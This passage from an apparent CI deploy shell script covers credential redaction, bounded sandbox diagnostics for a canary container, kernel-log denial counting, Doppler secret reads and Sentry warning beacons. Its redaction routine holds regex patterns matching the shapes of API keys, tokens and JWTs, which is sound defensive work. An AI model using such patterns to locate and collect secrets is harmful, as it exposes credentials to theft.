    _target="${_target//"${_vs[_best]}"/"<redacted:${_ks[_best]}>"}"
  done
  return 0
}

_cred_err_tail() {
  local _e _rc=0
  _e="$(set -o pipefail; printf '%s' "${1:-}" \
    | LC_ALL=C tr -c '[:print:]' ' ' \
    | LC_ALL=C tr '"' "'" \
    | sed -E 's/dp\.[a-z]{2,}\.[A-Za-z0-9._-]*/dp.REDACTED/g' \
    | sed -E 's/(^|[^A-Za-z0-9])(sk|pk|rk)_(live|test)_[A-Za-z0-9]+/\1\2_\3_REDACTED/g' \
    | sed -E 's/eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]+/eyJ.REDACTED/g' \
    | sed -E 's/(^|[^A-Za-z0-9])(gh[pousr]|sbp|dop_v1|whsec|xox[baprs])_[A-Za-z0-9_-]+/\1\2_REDACTED/g')" || _rc=$?
  if (( _rc != 0 )); then printf '%s' '<sanitize_failed>'; return 0; fi
  # Pre-clamp to 64 KiB before the value arm. `docker exec` streams the child's output with
  # no cap, and bash literal substitution is quadratic in MATCH COUNT: measured during #8026
  # review, a 4 MB stderr made of a repeated env value took 148 s in the loop below -- on the
  # failure path, where rollback timing matters. Only the last 200 chars survive anyway.
  # The shape rules above already ran on the FULL input, so a shape-token straddling this
  # cut is already `REDACTED`; a VALUE straddling it would need to be longer than 64 KiB
  # minus the 200-char tail to leak anything, which no env value is. Redaction still
  # precedes the 200-char truncation (F14), because this clamp is not that truncation.
  if (( ${#_e} > 65536 )); then _e="${_e:$(( ${#_e} - 65536 ))}"; fi
  _cred_redact_env_values _e
  # Bash does NOT clamp a negative substring offset: `${_e: -200}` on a 12-byte string yields the
  # EMPTY string, not the whole string (the same trap `_login_hatch` documents and that
  # ci-deploy.test.sh pins). Hence the explicit length test rather than the idiomatic one-liner.
  if (( ${#_e} > 200 )); then _e="${_e:$(( ${#_e} - 200 ))}"; fi
  printf '%s' "$_e"
}

# CANARY_DIAG_BEGIN
# Canary sandbox self-diagnosis (#9871 / #9860). Two production deploy failures (a file-capped bwrap
# refusing with "Unexpected capabilities", then execve EPERM once the bounding grant was removed) were
# diagnosed from a 200-character stderr tail and cost hours, because nothing recorded the container's
# capability sets, the binary's file caps, its provenance or the posture it ran under. When the blocking
# probe fails -- or the faithful canary reports sandbox_broken -- this runs ONE bounded read-only bundle
# inside the still-running canary and emits it as SOLEUR_CANARY_SANDBOX_DIAG journald lines, which ship
# to Better Stack with the rest of the ci-deploy tag.
#
# Contract: it can never change the deploy's verdict. Callers invoke it only as `... || true`; it touches
# no global, never BWRAP_RC/BWRAP_ERR/CANARY_HEALTHY or the state file; the exec is bounded by
# CANARY_DIAG_TIMEOUT (+3 s kill-after) and its output by `head -c`, every host-side docker call by
# `timeout 3` and each host kernel-log read by `timeout -k 1 3` (_canary_kdeny_read; census D10g);
# and every value passes through _cred_err_tail (shape + env-value redaction, 200-char tail) before
# it reaches a sink. It prints derived facts only -- no environment dump: the only
# printenv calls name BUILD_SHA / BUILD_VERSION. Run as the image USER, the same uid and caps the
# failing probe had. The two call sites are mutually exclusive in one run (a legacy failure exits
# before the faithful canary runs), so there is no once-per-deploy latch. Rows are short on purpose:
# _cred_err_tail keeps the LAST 200 characters, so a long value loses its identifying head. The
# host-side posture is therefore split (`host` = caps + AppArmor, `hostsec` = SecurityOpt entries
# cut to 40 chars -- docker inlines the whole ~12 KB seccomp profile there) and the bundle ends with
# a `done` row carrying the exec's own exit status, so "ran and found nothing" is distinguishable
# from "timed out" (124) or "never ran". Section meanings: runbook canary-probe-set.md, "Canary
# sandbox DIAG bundle".
# Default 30: the in-container script runs five `timeout 5` probes (25 s worst case), so a 25 s cap left no margin for the last row.
CANARY_DIAG_TIMEOUT="${CANARY_DIAG_TIMEOUT:-30}"
[[ "$CANARY_DIAG_TIMEOUT" =~ ^[1-9][0-9]?$ ]] && (( CANARY_DIAG_TIMEOUT <= 60 )) || CANARY_DIAG_TIMEOUT=30
CANARY_DIAG_SCRIPT='p() { printf "%s %s\n" "$1" "$2"; }
k() { cat "$1" 2>/dev/null || echo n/a; }
p id "uid=$(id -u) gid=$(id -g)"
p proc "$(sed -n "s/^\(Cap[A-Za-z]*\|NoNewPrivs\|Seccomp\):[[:space:]]*/\1=/p" /proc/$$/status | tr "\n" " ")"
p lsm "$(cat /proc/self/attr/current 2>&1 | cut -c1-100)"
p files "bwrap=$(stat -c "%a/%U/%s" /usr/bin/bwrap 2>&1) shim=$(stat -c "%a/%U/%s" /usr/local/bin/bwrap 2>&1) which=$(command -v bwrap) real=$(readlink -f /usr/bin/bwrap)"
if command -v getcap >/dev/null 2>&1; then
  c=$(timeout 5 getcap /usr/bin/bwrap /usr/local/bin/bwrap 2>&1 | tr "\n" " ")
  p caps "bwrap=${c:-none}"
else
  p caps "getcap=absent"
fi
p prov "sha=$(printenv BUILD_SHA) ver=$(printenv BUILD_VERSION)"
v=$(timeout 5 /usr/bin/bwrap --version 2>&1); r=$?
p direct_version "rc=$r $(printf %s "$v" | head -n 1 | cut -c1-100)"
v=$(timeout 5 /usr/bin/bwrap --new-session --dev /dev --unshare-pid --bind / / -- true 2>&1); r=$?
p direct_probe "rc=$r $(printf %s "$v" | head -n 1 | cut -c1-120)"
v=$(timeout 5 /usr/bin/bwrap --unshare-user --unshare-pid --proc /proc --dev /dev --bind / / -- true 2>&1); r=$?
p sdk_probe "rc=$r $(printf %s "$v" | head -n 1 | cut -c1-120)"
v=$(timeout 5 /usr/bin/bwrap --unshare-user --unshare-pid --dev /dev --bind / / -- true 2>&1); r=$?
p sdk_noproc "rc=$r $(printf %s "$v" | head -n 1 | cut -c1-120)"
p kernel_ns "restrict=$(k /proc/sys/kernel/apparmor_restrict_unprivileged_userns) clone=$(k /proc/sys/kernel/unprivileged_userns_clone) max=$(k /proc/sys/user/max_user_namespaces)"'

# _canary_diag_emit <trigger: legacy|faithful|sdk_smoke> <section> <raw>: the ONLY emitter. Scrubs first, then writes one line with
# the free text LAST and quote-bounded (ADR-115 trusted region: consumers anchor on val="[^"]*"$). The
# `||` printf keeps the record on the webhook leg if journald is unavailable.
_canary_diag_emit() {
  local val
  val="$(_cred_err_tail "${3:-}")" || val="<sanitize_failed>"
  logger -t "$LOG_TAG" "SOLEUR_CANARY_SANDBOX_DIAG: image=$IMAGE:$TAG trigger=$1 section=$2 val=\"${val:-<empty>}\"" \
    || printf '%s\n' "SOLEUR_CANARY_SANDBOX_DIAG: image=$IMAGE:$TAG trigger=$1 section=$2 val=\"${val:-<empty>}\""
  return 0
}

# _canary_kdeny_read: one bounded, scrubbed read of the HOST kernel stream, printed as ONE status line.
#   src=<journal|dmesg|none> j=<state> d=<skip|state> total=<n> hits=<n> mproc=<n> [fields]
# Why it exists: the first real bundle (#9860) narrowed the failure to `sdk_probe` ("Can't mount proc ...
# Operation not permitted") and ruled out the image, file caps, exec and the legacy probe. What is left is
# a kernel-side refusal, and the only host-side witness would be an AppArmor/audit line. "Could not read the
# stream" and "read it, nothing there" are DIFFERENT facts and only the second is evidence, so each rung
# reports its own state: ok (at least one real line and rc 0, or an anchored denial: readable text, NOT proof that audit records
# reach this stream) | empty (rc 0, no hint, no lines: what journalctl prints on systemd 261 for a user outside
# adm/systemd-journal) | noaccess (journalctl's or dmesg's own hint line and no real lines) | absent (127) |
# timeout (124/137) | error (any other rc, unless an anchored denial was read before the non-zero exit: that
# line is a real record, error text cannot match the anchor).
# The ladder is journal, then dmesg only when the journal is not ok.
# The journal rung tries the #10045 fixed-argv grant first (KDENY_KERNEL_STREAM: `sudo -n
# /usr/bin/journalctl` with the argv pinned below — kernel scope, bounded window, every granted
# read journal-audited via sudo's COMMAND= record). A grant-less host (rollout window, stale
# birth) is detected by sudo's OWN denial signature — non-zero rc with every non-blank captured
# line `sudo:`-prefixed — and falls back to the unprivileged read, so `noaccess`/`empty` stays
# the EXPECTED outcome there (kernel.dmesg_restrict=1 is the host baseline), never a new class.
# Counts: a hit is an AUDIT RECORD (the line starts, after dmesg's optional `[ts] `, with `audit: type=1400|1326
# audit(<ts>:<n>): `) that carries apparmor="DENIED" or is the seccomp type 1326. Anchoring matters: printk
# lines that merely echo tenant-chosen text (a segfault line naming a mapped file) must not be able to carry the
# markers. Type 1400 alone is not enough (it also carries complain-mode ALLOWED/AUDIT records); `mproc` = the
# hits that are a procfs MOUNT denial (operation="mount" AND fstype="proc"). A bare profile name or comm="bwrap"
# is NOT a hit test: the production container shares the soleur-bwrap profile, so a hit is HOST-wide, and the
# dmesg rung is not time-bound. `fields` come from a CLOSED key allowlist with no name/comm/pid key and are cut
# from anchored records only, with `fstype` limited to a short token (mount(2) lets a tenant pick that string).
# This is the sanctioned exception to git-data-bootstrap.sh's "never raw kernel lines" rule: values of a fixed key
# set, not lines. Both reads take the NEWEST lines first (tac), so the 64 KiB cap drops the oldest, never the
# denial that happened seconds ago. No /var/log, no follow flag: every read is `timeout -k 1 3`; the only
# sudo use is the pinned KDENY_KERNEL_STREAM argv above (`timeout` stays outside sudo).
# SOLEUR-DEBT: diagnostic row added for the #9860 sandbox failure (cause named H6; the shim-side fix is
# #10032). The least-privilege kernel-stream read grant (#10045) ships with this change and lands
# on-host via the delivery bridges' next apply, so the disposition fork resolves to keep: the row is
# functional evidence while #9860 soaks; demote or remove once #9860's closure makes the row moot.
_canary_kdeny_read() {
  local rung raw rc state src=none j=none d=skip total=0 hits=0 mproc=0 fields="" counts first line t h m hint
  for rung in journal dmesg; do
    rc=0
    if [[ "$rung" == journal ]]; then
      raw="$(timeout -k 1 3 sudo -n /usr/bin/journalctl -k -n 400 --since=-5min --no-pager -o cat 2>&1 | tac | head -c 65536; exit "${PIPESTATUS[0]}")" || rc=$?
      # Sudo's OWN denial signature — the #10045 grant has not landed on this host: non-zero
      # rc, at least one RECOGNIZED denial phrase (so a bare `sudo:` warning like
      # `sudo: unable to resolve host` on an accepted-but-failed run cannot masquerade as a
      # denial), and NO non-blank line outside the denial class. The class is BOTH fleet
      # shapes: sudo-rs' `sudo:`-prefixed denial (the recorded `sudo: deploy : command not
      # allowed`) and GNU sudo's `Sorry, user deploy is not allowed to execute …` (unprefixed —
      # the shape infra-config-apply.sh:742's matcher already enumerates). Only that exact
      # shape falls back to the pre-grant unprivileged read; a run sudo ACCEPTED classifies
      # through the machine below (journalctl-under-root failure is a real error, never a
      # grant-absence).
      if (( rc != 0 )) \
        && grep -qE '^(sudo:|Sorry,)' <<<"$raw" \
        && grep -qE 'Sorry,|command not allowed|password is required|not allowed to execute|may not run|is not in the sudoers file' <<<"$raw" \
        && ! grep -qvE '^(sudo:|Sorry,|[[:space:]]*$)' <<<"$raw"; then
        rc=0
        raw="$(timeout -k 1 3 journalctl -k -n 400 --since=-5min --no-pager -o cat 2>&1 | tac | head -c 65536; exit "${PIPESTATUS[0]}")" || rc=$?
      fi
      # sudo's own diagnostics (`sudo: unable to resolve host`, `sudo:`-prefixed warnings on
      # an ACCEPTED run) merged into `raw` via 2>&1: strip them before classification so a
      # warning line cannot count as a journal line (`empty` misread as `ok`). A kernel line
      # cannot carry the `sudo:` prefix. (Denials are not affected — this strip runs after
      # the signature check, and the denial arm reassigns raw wholesale anyway.)
      raw="$(printf '%s\n' "$raw" | grep -v '^sudo:' || true)"
    else
      raw="$(timeout -k 1 3 dmesg 2>&1 | tail -n 400 | tac | head -c 65536; exit "${PIPESTATUS[0]}")" || rc=$?
    fi
    counts="$(printf '%s\n' "$raw" | awk '
      /^Hint: You are currently not seeing messages/ || /^No journal files were opened due to insufficient permissions/ || /^dmesg: read kernel buffer failed:/ || /^Failed to .*(Permission denied|Operation not permitted)/ { hint++; next }
      /^[[:space:]]+(Users in groups .* can see all messages\.|Pass -q to turn off this notice\.)$/ { next }
      /^-- / || /^[[:space:]]*$/ { next }
      { total++
        if ($0 ~ /^(\[[ 0-9.]+\] )?audit: type=(1400|1326) audit\([0-9.]+:[0-9]+\): / && ($0 ~ /apparmor="DENIED"/ || $0 ~ /^(\[[ 0-9.]+\] )?audit: type=1326 audit\(/)) {
          hits++
          if ($0 ~ /operation="mount"/ && $0 ~ /fstype="proc"/) { mproc++; if (mline == "") mline = $0 }
          else if (hline == "") hline = $0
        }
      }
      END { printf "%d %d %d %d\n%s\n", total + 0, hits + 0, mproc + 0, hint + 0, (mline != "" ? mline : hline) }')" || counts=""
    first="${counts%%$'\n'*}"; line=""
    if [[ "$counts" == *$'\n'* ]]; then line="${counts#*$'\n'}"; fi
    IFS=' ' read -r t h m hint <<< "$first" || true
    [[ "${t:-}" =~ ^[0-9]+$ ]] || t=0
    [[ "${h:-}" =~ ^[0-9]+$ ]] || h=0
    [[ "${m:-}" =~ ^[0-9]+$ ]] || m=0
    [[ "${hint:-}" =~ ^[0-9]+$ ]] || hint=0
    if (( t > 9999 )); then t=9999; fi
    if (( h > 9999 )); then h=9999; fi
    if (( m > 9999 )); then m=9999; fi
    state=ok
    if (( rc == 127 )); then state=absent
    elif (( rc == 124 || rc == 137 )); then state=timeout
    elif (( t == 0 )); then
      if (( hint > 0 )); then state=noaccess
      elif (( rc == 0 )); then state=empty
      else state=error
      fi
    elif (( rc != 0 && h == 0 )); then state=error
    fi
    if [[ "$rung" == journal ]]; then j="$state"; else d="$state"; fi
    if [[ "$state" == ok ]]; then
      if [[ "$rung" == journal ]]; then src=journal; else src=dmesg; fi
      total=$t; hits=$h; mproc=$m
      if [[ -n "$line" ]]; then
        fields="$(printf '%s\n' "$line" | awk '
          BEGIN { q = "\""; n = split("operation profile fstype error info requested_mask denied_mask syscall", K, " ") }
          { for (i = 1; i <= n; i++) {
              k = K[i]
              if (match($0, "(^| )" k "=" q "[^" q "]*" q) || match($0, "(^| )" k "=[^ ]+")) {
                v = substr($0, RSTART, RLENGTH); sub(/^ /, "", v)
                if (k == "fstype" && v !~ /^fstype=([A-Za-z0-9_.-]+|"[A-Za-z0-9_.-]+")$/) continue
                out = out v " "
              } } }
          END { printf "%s", out }')" || fields=""
        fields="${fields% }"; fields="${fields:0:130}"
      fi
      break
    fi
  done
  printf 'src=%s j=%s d=%s total=%s hits=%s mproc=%s%s' "$src" "$j" "$d" "$total" "$hits" "$mproc" "${fields:+ $fields}"
  return 0
}

# emit_canary_sandbox_diag <legacy|faithful|sdk_smoke>: always returns 0. In-container section names are an
# allowlist -- anything else the exec prints (a daemon error, a forged first word) is `raw`, so only
# this function can mint host/hostsec/kernel/kdeny/done.
emit_canary_sandbox_diag() {
  local trigger="${1:-legacy}" out line sec rest n=0 capped=0 exec_rc=0
  out="$(timeout -k 3 "$CANARY_DIAG_TIMEOUT" docker exec soleur-web-platform-canary /bin/sh -c "$CANARY_DIAG_SCRIPT" soleur-canary-diag 2>&1 | head -c 8192; exit "${PIPESTATUS[0]}")" || exec_rc=$?
  while IFS= read -r line; do
    [[ -n "$line" ]] || continue
    if (( n >= 16 )); then capped=1; break; fi
    n=$(( n + 1 ))
    sec="${line%% *}"; rest="${line#* }"
    if ! [[ "$sec" =~ ^(id|proc|lsm|files|caps|prov|direct_version|direct_probe|sdk_probe|sdk_noproc|kernel_ns)$ && "$line" == *" "* ]]; then sec="raw"; rest="$line"; fi
    _canary_diag_emit "$trigger" "$sec" "$rest"
  done <<< "$out"
  _canary_diag_emit "$trigger" host "$(timeout 3 docker inspect -f 'capadd={{.HostConfig.CapAdd}} capdrop={{.HostConfig.CapDrop}} priv={{.HostConfig.Privileged}} aa={{.AppArmorProfile}}' soleur-web-platform-canary 2>&1 | head -c 400)"
  _canary_diag_emit "$trigger" hostsec "$(timeout 3 docker inspect -f '{{range .HostConfig.SecurityOpt}}{{printf "%.40s" .}} {{end}}' soleur-web-platform-canary 2>&1 | head -c 400)"
  _canary_diag_emit "$trigger" kernel "kernel=$(uname -r 2>&1) docker=$(timeout 3 docker version --format '{{.Server.Version}}' 2>&1 | head -c 60)"
  _canary_diag_emit "$trigger" kdeny "$(_canary_kdeny_read)"
  _canary_diag_emit "$trigger" "done" "exec_rc=$exec_rc lines=$n capped=$capped bytes=${#out}"
  return 0
}
# CANARY_DIAG_END

# _now_ms: milliseconds since the epoch, from bash's own EPOCHREALTIME.
#
# NOT `date +%s%3N`. The %3N precision suffix is a GNU coreutils extension, and this repo's
# hosts do not all ship GNU date -- uutils coreutils 0.8.0 (measured) IGNORES the precision and
# emits full nanoseconds, so `date +%s%3N` yields a 19-digit value there and a 13-digit value
# under GNU. Differencing those silently produces a garbage duration on one of the two. Bash's
# builtin has no such variance. It DOES honour LC_NUMERIC, so the separator class covers a
# comma-decimal locale; the `date` arm is a bash-4 fallback only.
# Prints ms, or NOTHING when it cannot measure. It never fabricates and never aborts.
#
# The old `date +%s * 1000` fallback rendered whole seconds into a field named `ms`, which
# is indistinguishable from a real sub-second measurement -- and `ms` exists precisely to
# separate "container not settled" from "child was signalled". `scripts/lib/test-contention.sh`
# refuses the same thing in the same words ("a fabricated zero is indistinguishable from a
# lock that was free on the first try"). Callers render the empty return as `ms=unknown`.
_now_ms() {
  local _t="${EPOCHREALTIME:-}"
  [[ -n "$_t" ]] || return 0
  _t="${_t/[.,]/}"
  # Validate before arithmetic: a non-numeric operand inside $(( )) is a FATAL expansion
  # error that exits the shell even under `|| true`, so an unvalidated read here could
  # abort a deploy from the instrument that only exists to time it.
  [[ "$_t" =~ ^[0-9]+$ ]] || return 0
  printf '%s' "$(( 10#${_t} / 1000 ))"
}

# _doppler_get_observed <SECRET_NAME> <DEST_VAR> (#7095): read one prd secret and MEASURE the
# read. Assigns the value to DEST_VAR (via `printf -v`, NOT a command substitution — the call
# sites need the measurements, and a `$( )` subshell would discard every global set here) and
# sets three observations:
#   CRED_RC    — doppler's exit code, or 'parse_error'
#   CRED_EMPTY — 1 when stdout was empty, 0 otherwise
#   CRED_ERR   — the bounded / control-stripped / dp.st.-redacted stderr tail
# Returns 0 iff the read produced a value.
#
# The stderr is what this exists for. Before #7095 all three zot-gate reads ended in
# `2>/dev/null || true`, so on 2026-07-30 the host emitted "ZOT_REGISTRY_URL unset — GHCR path
# (dark, pre-provisioning)" on eight consecutive releases while the actual cause — a revoked
# service token — was being thrown away one character at a time.
#
# Record shape `<stderr>\036<rc>\036<value>`, parsed from the END with ##/% so an RS occurring
# inside the stderr cannot corrupt the rc or the value. Precedent and mechanism:
# _docker_login_capture — including its reason for using no temp file at all. A bare `mktemp` is
# an abort vector under `set -e` when /tmp is full, i.e. the instrument would wedge the deploy in
# one of the scenarios it exists to diagnose.
_doppler_get_observed() {
  local _name="${1:-}" _dest="${2:-}"
  local _rec _rc=0 _r1 _val _o=""
  CRED_RC=""; CRED_EMPTY=1; CRED_ERR=""
  # stdout -> the INNER $( ) -> $_o, the secret VALUE; it reaches $_dest and never a sink.
  # stderr -> fd3 -> the OUTER $( ) -> the head of the record.
  _rec="$( { _o="$(timeout "$DOPPLER_GET_TIMEOUT" doppler secrets get "$_name" --plain --project soleur --config prd 2>&3 3>&-)" || _rc=$?; printf '\036%s\036%s' "$_rc" "$_o"; } 3>&1 )"
  _val="${_rec##*$'\036'}"
  _r1="${_rec%$'\036'*}"
  CRED_RC="${_r1##*$'\036'}"
  CRED_ERR="$(_cred_err_tail "${_r1%$'\036'*}")"
  # Numeric guard, same standard the login capture is held to: "rc can never echo input" is
  # STRUCTURAL here rather than argued from the end-anchored parse alone.
  case "$CRED_RC" in ''|*[!0-9]*) CRED_RC='parse_error' ;; esac
  if [[ -n "$_val" ]]; then CRED_EMPTY=0; else CRED_EMPTY=1; fi
  printf -v "$_dest" '%s' "$_val"
  [[ "$CRED_RC" == "0" && "$CRED_EMPTY" == "0" ]]
}

# _doppler_get_or_report <SECRET_NAME> <DEST_VAR> [tries] [sleep] [retry_on_empty] (#7095): read
# a prd secret, retry a bounded number of times on a failed read, and — when it is still failing
# — SAY SO on journald instead of silently yielding an empty string. Returns 0 iff a value was
# obtained.
#
#   SOLEUR_DEPLOY_CRED_FAIL secret=<NAME> rc=<n> empty=<0|1> err="<bounded stderr tail>"
#
# WHY RETRY, AND WHY BOUNDED (R25). `zot_gate_and_login` is annotated "Fail-open: never aborts
# the deploy". (It once added that cloud-init baked /etc/default/soleur-ghcr-read for a
# fresh-boot GHCR login; #8036 1c retired this script's reader of that file and #8036 1d
# stopped fresh hosts from writing it. web-1 keeps its first-boot copy, a revoked value.)
# A cold-boot deploy must still proceed when Doppler answers empty at the boot instant, so a
# transient Doppler blip must never change the OUTCOME of a deploy; a bounded retry absorbs the blip so it cannot
# be MISREPORTED as a dead credential. It is not an outage-waiting loop: the caller degrades onto
# exactly the path it took before either way. The zot-gate callers pass the default 2/2s (that
# path had NO retry at all before); the GHCR prelude callers pass 3/5s, which is byte-for-byte
# the schedule its hand-rolled `until` loops already used — this replaced the loops to gain the
# measurement, NOT to change the timing.
#
# DELIBERATELY NOT A CLASSIFIER. An earlier draft mapped the stderr onto
# auth|network|config_dir|notfound|unknown. Cut, and the reasons are binding on anyone editing
# this: (a) the tail is a SUPERSET of the class — the class is derived FROM the tail, so emitting
# the tail loses nothing and drops a mapping table that silently degrades to `unknown` on the next
# doppler release; (b) `config_dir` is provably dead on this surface (the unit runs
# PrivateTmp=true, which makes the #6536 class structurally impossible here); (c) decisively, the
# enum has NO FIELD for `rc=0 empty=1` — the shape the host's own vector.service suggests is the
# live one, since `doppler run` kept exec'ing off the same dead EnvironmentFile throughout the
# incident. Observation first. A taxonomy can be derived later from tails somebody has read.
_doppler_get_or_report() {
  local _name="${1:-}" _dest="${2:-}" _tries="${3:-2}" _nap="${4:-2}" _retry_empty="${5:-0}" _n=1
  while :; do
    _doppler_get_observed "$_name" "$_dest" && return 0
    # `[[ … ]] && break` (not `(( … ))`): under `set -e` the failing test is not the LAST command
    # of the AND-list, so it cannot abort — the same idiom the prelude's retry loops already use.
    [[ "$_n" -ge "$_tries" ]] && break
    # R25's "keys on rc, not on a taxonomy". A NON-ZERO rc is the shape a transient/network blip
    # takes, and it is the only shape a retry can fix. An rc=0 read that returned nothing is not
    # transient — the server answered, cleanly, with nothing — so retrying it only spends deploy
    # wall-clock to learn the same fact twice. The GHCR prelude opts INTO the empty retry (arg 5)
    # because its hand-rolled loops already did exactly that for #6090's cold-boot case, where
    # Doppler answers EMPTY at the boot instant and a retry genuinely recovers.
    [[ "$CRED_RC" != "0" || "$_retry_empty" == "1" ]] || break
    _n=$(( _n + 1 ))
    sleep "$_nap"
  done
  logger -t "$LOG_TAG" "SOLEUR_DEPLOY_CRED_FAIL secret=${_name} rc=${CRED_RC} empty=${CRED_EMPTY} err=\"${CRED_ERR}\""
  return 1
}

# zot_gate_degraded_event <reason> [login_class] [login_http] [login_hatch]: WARNING beacon for when zot is CONFIGURED
# (ZOT_REGISTRY_URL present) but the dark-launch gate could not activate it. Since #8036 1c this
# is NOT a silent revert to a second registry — there is no second registry, so the deploy fails
# terminally at `image_pull_failed` unless the same-version local-cache rescue applies. This
# beacon is therefore the ONLY carrier of WHY, and `pull_failure_event` tags the same status so
# the two can be joined from Sentry alone (hr-no-ssh-fallback-in-runbooks). It is emitted on
# EVERY dark return, including the no-Doppler arm, so a terminal state never lacks a cause. Silent during dark-launch for every reason
# that presupposes a configured registry — those fire only when ZOT_REGISTRY_URL is set.
# reason ∈ {probe_unreachable, creds_absent, login_failed, cred_read_failed,
#           no_doppler_binary, no_doppler_token}.
# A NEW reason MUST NOT contain any token `_pull_result_is_transient` or
# `_pull_result_is_auth_denied` match on (`timeout`, `connection reset`, `unauthorized`, …):
# the status is interpolated into pull_failure_event's detail string, which those predicates
# classify, so e.g. a `probe_timeout` value would silently retag every zot-dark deploy failure
# as pull_result=network and move it into a different Sentry grouping.
#
# #7103 R1 half (b) — the no-credential reasons (`no_doppler_binary` / `no_doppler_token`,
# one reason until #8036 1c split them) are the ONLY ones that deliberately fire with
# ZOT_REGISTRY_URL UNSET. That combination is precisely the dark fall-through: no credential to
# read a registry URL with, so the gate goes dark and the pull drops to a GHCR path whose read
# PAT is documented-revoked. Treating it as "nothing to report because nothing was configured"
# is what made the 2026-08-01 second invocation indistinguishable from healthy pre-provisioning.
# THE SENTRY BEACON IS NOT CREDENTIAL-INDEPENDENT. This said it was, "by construction", on the
# grounds that SENTRY_INGEST_DOMAIN/PROJECT_ID/PUBLIC_KEY come from the boot-baked
# /etc/default/webhook-deploy EnvironmentFile rather than from the re-deliverable token file.
# That is false, and measurably so:
#
#   grep -c SENTRY_INGEST_DOMAIN cloud-init.yml   -> 0
#
# cloud-init writes exactly three keys into webhook-deploy (DOPPLER_TOKEN, DOPPLER_CONFIG_DIR,
# DOPPLER_ENABLE_VERSION_CHECK). The Sentry components are delivered by
# soleur-doppler-token.tmpl into /etc/default/soleur-doppler-token — the SAME file whose absence
# raises a no-credential reason — and ci-deploy.sh only exports them when that file is readable.
# So on the `cred_file=absent|unreadable` path the guard below is false and NO event is posted:
# the beacon was silent in precisely the incident it was written to report.
#
# WHAT ACTUALLY CARRIES THIS SIGNAL is the `logger` line: LOG_TAG is `ci-deploy`, which IS in
# vector.toml's [sources.host_scripts_journald] SYSLOG_IDENTIFIER allowlist, so it reaches
# Better Stack independent of any credential. That is the layer to cite (ADR-159; layer 3, not
# the Sentry route), and it is why the line below is unconditional and the POST is not.
#
# Not fixed by baking SENTRY_* into cloud-init: web-1 carries lifecycle ignore_changes=[user_data]
# (server.tf), so that would be true only for a future fresh host while reading as true today —
# the delivery-is-not-activation trap this very ADR names. The residual (no Better Stack alert
# rule on ZOT_GATE_DEGRADED, so the journald line is queryable but does not page) is stated in
# the plan's Observability section rather than papered over here.
#
# Fail-open, same Sentry store transport as pull_failure_event — best-effort, never the only one.
zot_gate_degraded_event() {
  local reason="$1" login_class="${2:-}" login_http="${3:-}" login_hatch="${4:-}"
  # Reason-accurate: `(configured but inactive)` is the exact inverse of a no-credential reason,
  # whose whole trigger is ZOT_REGISTRY_URL being UNSET. The enum already says which state this
  # is; the parenthetical said the opposite for one of them and added nothing for the rest.
  logger -t "$LOG_TAG" "ZOT_GATE_DEGRADED: reason=$reason (zot not in use for this deploy — there is no GHCR fallback since #8036 1c: this deploy fails unless the same-version local-cache rescue applies)"
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    # #6497: login_class + login_http make `login_failed` DIAGNOSABLE — it was one
    # undifferentiated bucket for credential/authz/transport/TLS, so 14 live WEB-PLATFORM-5B
    # events could not say which. `login_class`, `login_http` and `login_hatch` are empty for the
    # non-login reasons (probe_unreachable, creds_absent), which have no login outcome to report.
    # `login_registry` is the exception and always rides: it is the hardcoded constant "zot"
    # (this emitter is zot-only), so it is never empty, including on those two reasons. (This
    # said "All three login_* fields" — there are FOUR, and the fourth was added 13 lines below
    # in the same edit that left the count at three.)
    # host_id reuses the #6396 pull_failure_event precedent: the beacon carried no host
    # attribution, so "which host" was unanswerable from Sentry alone. HOST_ID is empty-safe.
    # ONLY the enum + status code + the closed-vocabulary hatch cross this boundary — never the
    # raw stderr, which can echo a username (and, from some registries, the attempted credential).
    #
    # TAGS vs EXTRA is a real constraint, not bookkeeping. `login_hatch` carries `stderr_chars`,
    # an unbounded-cardinality integer; as a Sentry TAG it would degrade the tag index and decay
    # search on the very issue this change exists to make searchable. The empty-vs-unmatched
    # split needs only len=0 vs len>0 — the precise value is diagnostic CONTEXT, not a facet.
    # So: enums stay tags, the hatch goes in `extra`.
    #
    # `login_registry` — NOT `registry`, which is already taken in this same tags object by the
    # event-type discriminator "zot-gate-degraded". A second `registry` key is silently last-wins
    # in jq and would have destroyed that tag. The field is here (rather than being implied by
    # the event name) so that if a GHCR login ever routes to a Sentry event, a GHCR failure can
    # never be filed under a zot-gate issue — the exact host/subsystem attribution error #6497
    # itself suffers from. GHCR is journald-only TODAY, by the Sentry-volume decision.
    payload="$(jq -n --arg r "$reason" --arg h "${HOST_ID:-}" --arg lc "$login_class" --arg lh "$login_http" --arg hx "$login_hatch" \
      '{message: ("zot gate degraded (" + $r + ") — zot is the SOLE pull path; this deploy fails unless the same-version local-cache rescue applies"),
        level: "warning", platform: "other", logger: "ci-deploy",
        tags: {feature: "supply-chain", op: "image-pull", registry: "zot-gate-degraded", zot_gate_reason: $r, host_id: $h, login_class: $lc, login_http: $lh, login_registry: "zot"},
        extra: {login_hatch: $hx}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "ZOT_GATE: Sentry POST failed"
  fi
}

# #8036 1c: `refetch_ghcr_and_relogin()` was DELETED here, together with the ~37-line header
# block that documented its typed stdout control channel. Both of its callers — the prelude's
# §1A stale-baked-cred arm and `_ghcr_pull_or_recover`'s auth-denied leg — went with it: the
# credential it re-fetched (`GHCR_READ_TOKEN`, Doppler soleur/prd) has been REVOKED since
# 2026-07-29, so every re-fetch+relogin it performed was a guaranteed failure, twice per deploy,
# 89 times a week. That is what `stage=relogin_failed` was reporting.
#
# The classifier helpers it shared with the zot gate — `_docker_login_capture`,
# `_docker_login_failure_class`, `_docker_login_http_status`, `_login_hatch`, `_login_kw`,
# `_login_tok` — all SURVIVE: `zot_gate_and_login` still calls them. Only the GHCR call sites
# are gone. Likewise `_pull_result_is_auth_denied` and `_pull_result_is_transient`, which
# `pull_failure_event` still uses for its `pull_result` classification.

# _ghcr_cfg_probe <label> <path>: append four CLOSED-VOCABULARY tokens describing one docker
